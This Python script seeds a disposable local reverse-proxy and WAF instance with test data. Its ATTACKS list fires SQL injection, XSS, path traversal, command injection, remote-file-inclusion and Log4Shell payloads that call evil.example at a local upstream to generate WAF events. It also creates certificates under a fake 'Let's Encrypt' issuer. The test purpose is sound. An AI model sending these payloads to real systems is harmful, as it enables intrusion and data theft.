#!/usr/bin/env python3
"""Seed a throw-away Dunree instance (started with -noauth -dev -default_inbound_port N) with realistic data:
a dozen proxy rules, CAPTCHA on some of them, a WAF policy, and WAF events produced by attack-looking requests
sent through the proxy to an in-process upstream. Never run it against a real instance.

Usage: seed.py --url http://127.0.0.1:28783 --proxy-port 28443 [--upstream-port 28901] [--keep-upstream]
"""
import argparse
import http.client
import http.cookiejar
import http.server
import json
import re
import ssl
import threading
import time
import urllib.parse
import urllib.request

ap = argparse.ArgumentParser()
ap.add_argument("--url", required=True)
ap.add_argument("--proxy-port", type=int, required=True)
ap.add_argument("--upstream-port", type=int, default=28901)
ap.add_argument("--hosts", default="")
ap.add_argument("--domain", default=".example.test")
ap.add_argument("--keep-upstream", action="store_true", help="keep serving after seeding (until Ctrl-C)")
args = ap.parse_args()

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
html = opener.open(args.url + "/").read().decode()
token = re.search(r'zoraxy.csrf.Token" content="([^"]+)"', html).group(1)


def api(path, data=None, method=None):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(args.url + path, data=body, method=method or ("POST" if data is not None else "GET"))
    req.add_header("X-CSRF-Token", token)
    with opener.open(req) as r:
        txt = r.read().decode()
    try:
        return json.loads(txt)
    except ValueError:
        return txt


class Upstream(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(b"upstream ok\n")

    do_POST = do_GET

    def log_message(self, *a):
        pass


srv = http.server.ThreadingHTTPServer(("127.0.0.1", args.upstream_port), Upstream)
threading.Thread(target=srv.serve_forever, daemon=True).start()

HOSTS = ["shop", "blog", "api", "grafana", "git", "wiki", "mail", "cloud", "status", "docs", "media", "admin"]
TAGS = {"shop": "public,prod", "blog": "public", "api": "prod", "grafana": "internal", "git": "internal",
        "wiki": "internal", "admin": "internal"}
DOM = args.domain
if args.hosts:
    HOSTS = args.hosts.split(",")
for h in HOSTS:
    r = api("/api/proxy/add", {"type": "host", "rootname": h + DOM, "ep": "127.0.0.1:%d" % args.upstream_port,
                               "tls": "false", "tlsval": "false", "bypassGlobalTLS": "false", "tags": TAGS.get(h, "")})
    if isinstance(r, dict) and r.get("error"):
        print("add", h, r["error"])

TS = {"captchaProvider": "0", "captchaSiteKey": "1x00000000000000000000AA", "captchaSecretKey": "1x0000000000000000000000000000000AA"}
caps = {
    "shop": dict(TS, captchaTitle="Shop security check", captchaHeading="One quick check", captchaAccent="#d9480f",
                 captchaTheme="light", captchaSessionDuration="7200", turnstileMode="managed"),
    "blog": dict(TS, captchaSessionDuration="86400"),
    "admin": dict(TS, captchaSessionDuration="900", captchaBlockedMessage="Admin area. Your request was blocked."),
    "api": {"captchaProvider": "1", "captchaSiteKey": "6LeIxAcTAAAAAJcZVRqyHh71UMIEGNQ_MXjiZKhI",
            "captchaSecretKey": "6LeIxAcTAAAAAGG-vFI1TnRWxMZNFuojJ4WifJWe", "captchaRecaptchaVersion": "v2"},
    "wiki": {"captchaProvider": "2", "captchaSecretKey": "0123456789abcdef0123456789abcdef", "captchaSessionDuration": "3600"},
}
for h, extra in caps.items():
    d = {"rootname": h + DOM, "captcha": "true"}
    d.update(extra)
    r = api("/api/proxy/edit", d)
    if isinstance(r, dict) and r.get("error"):
        print("captcha", h, r["error"])

# WAF: detection only for everything that inherits, block on two, off on one
pol = {"Enabled": True, "DefaultMode": "detection_only", "ParanoiaLevel": 1, "InboundThreshold": 5,
       "MaxBodyBytes": 131072, "AllowEndpointOverride": False, "ExcludedRuleIDs": ["920350"],
       "PathExclusions": [{"Path": "/api/search", "Exact": False, "RuleIDs": ["942100"]}],
       "TrustedPaths": [], "AllowedIPs": []}
print("waf policy", api("/api/waf/policy", {"policy": json.dumps(pol)}))
print("waf shop", api("/api/waf/endpoint/set", {"rootname": "shop" + DOM, "source": "block"}))
print("waf api", api("/api/waf/endpoint/set", {"rootname": "api" + DOM, "source": "block"}))
print("waf media", api("/api/waf/endpoint/set", {"rootname": "media" + DOM, "source": "off"}))

ATTACKS = [
    "/?id=1%27%20OR%20%271%27=%271", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "/../../../../etc/passwd",
    "/?cmd=;cat%20/etc/passwd", "/index.php?page=http://evil.example/shell.txt", "/?x=${jndi:ldap://evil.example/a}",
    "/wp-admin/install.php?id=1%20UNION%20SELECT%201,2,3", "/api/search?q=1%27%20or%20sleep(5)--",
    "/?file=....//....//etc/shadow", "/admin/.env", "/?q=%3Cimg%20src=x%20onerror=alert(1)%3E",
]
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
sent = 0
for i in range(70):
    host = HOSTS[(i * 5) % len(HOSTS)] + DOM
    src = "127.0.0.%d" % (2 + i % 9)
    try:
        c = http.client.HTTPSConnection("127.0.0.1", args.proxy_port, context=ctx, timeout=5, source_address=(src, 0))
        c.request("GET", ATTACKS[i % len(ATTACKS)], headers={"Host": host, "User-Agent": "Mozilla/5.0 (seed)" if i % 4 else "sqlmap/1.7"})
        c.getresponse().read()
        c.close()
        sent += 1
    except Exception as e:
        print("request failed:", e)
        break
print("sent %d attack requests" % sent)
time.sleep(0.5)
ev = api("/api/waf/events?limit=5")
print("events visible:", len(ev) if isinstance(ev, list) else ev)

def seed_certs():
    """Certificates with known expiry so the 90-day timeline can be checked: app.lan 62 days, files.lan 9 days and seven more from a fake
    'Let's Encrypt' issuer (test data only), wiki.lan 210 days from its own self-signed file (it covers wiki.lan only, so git.lan and grafana.lan stay without). git.lan and grafana.lan get none."""
    import os
    import subprocess
    import tempfile
    d = tempfile.mkdtemp(prefix="seedcerts")
    def run(*a):
        subprocess.run(a, cwd=d, check=True, capture_output=True)
    run("openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", "ca.key", "-out", "ca.pem", "-days", "3650", "-subj", "/O=Let's Encrypt/CN=R11")
    def upload(domain, kind, path):
        boundary = "----seed%d" % int(time.time() * 1000)
        data = open(os.path.join(d, path), "rb").read()
        body = ("--%s\r\nContent-Disposition: form-data; name=\"file\"; filename=\"%s\"\r\nContent-Type: application/x-pem-file\r\n\r\n" % (boundary, path)).encode() + data + ("\r\n--%s--\r\n" % boundary).encode()
        req = urllib.request.Request(args.url + "/api/cert/upload?ktype=%s&domain=%s" % (kind, domain), data=body, method="POST")
        req.add_header("X-CSRF-Token", token)
        req.add_header("Content-Type", "multipart/form-data; boundary=" + boundary)
        opener.open(req).read()
    for name, days, signed in (("app", 63, True), ("files", 10, True), ("wiki", 211, False), ("nas", 75, True), ("shop", 44, True), ("blog", 88, True), ("api", 33, True), ("docs", 120, True), ("media", 52, True), ("admin", 71, True)):
        host = name + DOM
        if signed:
            run("openssl", "req", "-newkey", "rsa:2048", "-nodes", "-keyout", name + ".key", "-out", name + ".csr", "-subj", "/CN=" + host, "-addext", "subjectAltName=DNS:" + host)
            open(os.path.join(d, name + ".ext"), "w").write("subjectAltName=DNS:%s\n" % host)
            run("openssl", "x509", "-req", "-in", name + ".csr", "-CA", "ca.pem", "-CAkey", "ca.key", "-CAcreateserial", "-out", name + ".pem", "-days", str(days), "-extfile", name + ".ext")
        else:
            run("openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", name + ".key", "-out", name + ".pem", "-days", str(days), "-subj", "/CN=" + host, "-addext", "subjectAltName=DNS:" + host)
        upload(host, "pub", name + ".pem")
        upload(host, "pri", name + ".key")
    # auto-renew on for the two certificates "issued here"; the wildcard file stays the owner's to replace
    print("acme email", api("/api/acme/autoRenew/email", {"set": "admin@example.lan"}))
    print("acme domains", api("/api/acme/autoRenew/setDomains", {"opr": "setSelected", "domains": json.dumps(["app.lan", "files.lan", "nas.lan", "shop.lan", "blog.lan", "api.lan", "docs.lan", "media.lan", "admin.lan"])}))
    print("acme enable", api("/api/acme/autoRenew/enable", {"enable": "true"}))
    print("certs seeded: app.lan 62 d, files.lan 9 d, wiki.lan 210 d (own)")


seed_certs() if DOM.endswith(".lan") else None


def seed_redirects():
    """Redirections as the Lists board shows them, with hit counts: the counters are filled by real requests through the proxy port."""
    for src, dst, code in (("old.lan/docs", "wiki.lan/docs", 301), ("shop.lan/sale", "shop.lan/offers", 307), ("mail.lan", "webmail.lan", 301)):
        print("redirect", src, api("/api/redirect/add", {"redirectUrl": src, "destUrl": dst, "forwardChildpath": "true", "requireExactMatch": "false", "redirectType": code, "deviceType": "all"}))
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    for host, path, n in (("old.lan", "/docs", 12), ("shop.lan", "/sale", 5), ("mail.lan", "/", 31)):
        for _ in range(n):
            try:
                c = http.client.HTTPSConnection("127.0.0.1", args.proxy_port, context=ctx, timeout=5)
                c.request("GET", path, headers={"Host": host})
                c.getresponse().read()
                c.close()
            except Exception as e:
                print("redirect request failed:", e)
                return


seed_redirects() if DOM.endswith(".lan") else None


def seed_rules():
    """The four rules of the Rules board (in this order) and one address each in the always-allow and always-block lists. Posted as JSON, like the editor does."""
    def post(url, body):
        req = urllib.request.Request(args.url + url, data=json.dumps(body).encode(), method="POST")
        req.add_header("X-CSRF-Token", token)
        req.add_header("Content-Type", "application/json")
        return json.loads(opener.open(req).read().decode() or "null")
    have = {r["name"] for r in (json.loads(opener.open(args.url + "/api/ruleset/rules?site=").read().decode()) or [])}
    def cond(field, op, value):
        return {"type": "cond", "field": field, "op": op, "value": value}
    rules = [
        ("Block admin paths", {"type": "and", "children": [cond("http.path", "starts_with", "/admin"), {"type": "not", "children": [cond("ip.src", "in", ["192.0.2.0/24"])]}]}, {"type": "block", "status": 403}, False, True),
        ("Slow down the API", {"type": "and", "children": [cond("http.host", "eq", "api.lan")]}, {"type": "rate_limit", "rate": 50}, False, True),
        ("Send old docs", {"type": "and", "children": [cond("http.path", "starts_with", "/old-docs")]}, {"type": "redirect", "status": 302, "url": "https://wiki.lan/docs"}, False, True),
        ("Maintenance banner", {"type": "and", "children": [{"type": "cond", "field": "http.header", "key": "X-Beta", "op": "exists"}]}, {"type": "set_response_header", "name": "X-Beta", "value": "1"}, True, False),
    ]
    for name, tree, action, dry, enabled in rules:
        if name in have:
            continue
        try:
            print("rule", name, bool(post("/api/ruleset/rule/create", {"site": "", "rule": {"name": name, "tree": tree, "action": action, "dry_run": dry, "enabled": enabled}})))
        except Exception as e:
            print("rule failed", name, e)
    print("allow", api("/api/whitelist/ip/add", {"ip": "192.0.2.0/24", "id": "default", "comment": "office"}))
    print("block", api("/api/blacklist/ip/add", {"ip": "198.51.100.7", "id": "default", "comment": "scanner"}))


seed_rules() if DOM.endswith(".lan") else None


def seed_list_pages():
    """The other list pages of the Lists board: two folder paths (one switched off), two of your own error pages, the web server running."""
    for path, dst in (("/files/", "192.0.2.20:8000"), ("/img/", "192.0.2.21:8080")):
        print("folder path", path, api("/api/proxy/vdir/add", {"type": "host", "endpoint": "app" + DOM, "path": path, "domain": dst, "reqTLS": "false", "skipValid": "false"}))
    for cls, title, message in (("404", "We could not find that page", "Check the address, or go back to the start page."), ("maintenance", "Back in a few minutes", "We are working on this site.")):
        print("error page", cls, api("/api/errorpages/template/set", {"class": cls, "title": title, "message": message}))
    print("error pages on", api("/api/errorpages/theme", {"enabled": "true"}))
    print("web server", api("/api/webserv/start", {}))


seed_list_pages() if DOM.endswith(".lan") else None

if args.keep_upstream:
    print("upstream serving on %d, Ctrl-C to stop" % args.upstream_port)
    try:
        while True:
            time.sleep(60)
    except KeyboardInterrupt:
        pass
